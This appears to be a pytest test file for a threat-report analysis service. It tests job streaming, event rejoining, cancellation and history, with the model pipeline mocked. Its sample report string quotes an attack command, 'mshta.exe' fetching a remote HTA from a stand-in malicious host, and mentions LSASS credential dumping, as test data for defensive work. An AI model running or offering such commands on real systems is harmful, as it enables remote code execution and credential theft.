"""Analysis jobs: streaming, rejoining, cancelling, and the run history."""

import json
import threading
import time

import pytest
from pydantic_ai.models.test import TestModel

from conftest import CORPUS, FakeGraph

from modules import jobs as jobs_module
from modules.jobs import JobStore
from modules.llm import Engine, Ledger
from modules.pipeline import analysis as pipeline
from modules.rule_writer import WrittenRules

REPORT = "The actor ran mshta.exe http://evil.example/a.hta, then dumped LSASS. C2 traffic went to 203.0.113.7."


@pytest.fixture
def fake_models(monkeypatch):
    analysis = {"indicators_of_compromise": {"ips": ["203.0.113.7"]}, "ttps": [], "threat_actors": [], "tools_or_malware": []}
    monkeypatch.setattr(pipeline, "summarize_threat_report", lambda text, engine: "Summary.")
    monkeypatch.setattr(pipeline, "build_graph", lambda doc, engine, url: FakeGraph(analysis))
    monkeypatch.setattr(pipeline, "digest", lambda graph: "digest")
    monkeypatch.setattr(pipeline, "write_rules", lambda graph, doc, engine, url: WrittenRules("", []))
    monkeypatch.setattr(pipeline, "hunting_queries", lambda summary, ttps, iocs, engine: {"queries": []})
    monkeypatch.setattr(pipeline, "translate_to_siem", lambda drafts, engine: {})
    monkeypatch.setattr(pipeline, "atomic_tests", lambda drafts, context, engine: [])


def _events(body: str) -> list:
    return [json.loads(line[6:]) for line in body.splitlines() if line.startswith("data: ")]


def _wait(job, timeout=30):
    deadline = time.time() + timeout
    while not job.done and time.time() < deadline:
        time.sleep(0.05)
    assert job.done


def _given(source):
    return source
    yield  # makes this a generator


def test_stream_rejoin_and_history(client, fake_models, monkeypatch):
    monkeypatch.setattr(pipeline, "acquire_url", lambda url, engine=None: _given(pipeline.Source(label=url, text=REPORT)))
    res = client.post("/api/analyze/stream", json={"url": "https://example.com/r", "api_key": "sk-test-0000000000000000"})
    assert res.status_code == 200
    events = _events(res.text)
    job_id = res.headers["X-Job-ID"]
    assert events[-1]["stage"] == "complete"
    assert [e["seq"] for e in events] == list(range(len(events)))
    assert all(e["job_id"] == job_id for e in events)

    # a client that dropped after three events gets the rest
    rest = _events(client.get(f"/api/jobs/{job_id}/events?after=3").text)
    assert [e["seq"] for e in rest] == list(range(3, len(events)))

    listing = client.get("/api/jobs").json()
    stored = next(j for j in listing["history"] if j["id"] == job_id)
    assert stored["status"] == "complete" and stored["report_id"] == events[-1]["data"]["id"]
    assert stored["usage"]["calls"] == 0


def test_unknown_job_is_404(client):
    assert client.get("/api/jobs/nope/events").status_code == 404
    assert client.delete("/api/jobs/nope").status_code == 404


def test_cancel_stops_the_run_and_saves_nothing(client):
    release = threading.Event()

    def slow_read():
        yield pipeline.event("fetching", 5, "...")
        release.wait(10)
        return pipeline.Source(label="https://example.com/slow", text=REPORT)

    engine = Engine(provider="openai", model="test-model", override=TestModel(), ledger=Ledger())
    job = jobs_module.jobs.start("https://example.com/slow", slow_read(), engine, CORPUS)
    assert client.delete(f"/api/jobs/{job.id}").json()["cancelled"] is True
    release.set()
    _wait(job)
    assert job.status == "cancelled" and job.report_id is None
    assert job.events[-1]["stage"] == "cancelled"
    assert engine.ledger.summary()["calls"] == 0, "no model was called after the cancel"


def test_unwatched_job_is_cancelled(monkeypatch):
    monkeypatch.setattr(jobs_module, "ABANDON_AFTER_S", 0)
    monkeypatch.setattr(jobs_module, "WATCH_EVERY_S", 0.05)
    release = threading.Event()

    def slow_read():
        yield pipeline.event("fetching", 5, "...")
        release.wait(10)
        return pipeline.Source(label="https://example.com/x", text=REPORT)

    store = JobStore()
    engine = Engine(provider="openai", model="test-model", override=TestModel(), ledger=Ledger())
    job = store.start("https://example.com/x", slow_read(), engine, CORPUS)
    deadline = time.time() + 5
    while not engine.ledger.cancelled and time.time() < deadline:
        time.sleep(0.05)
    release.set()
    _wait(job)
    assert job.status == "cancelled"
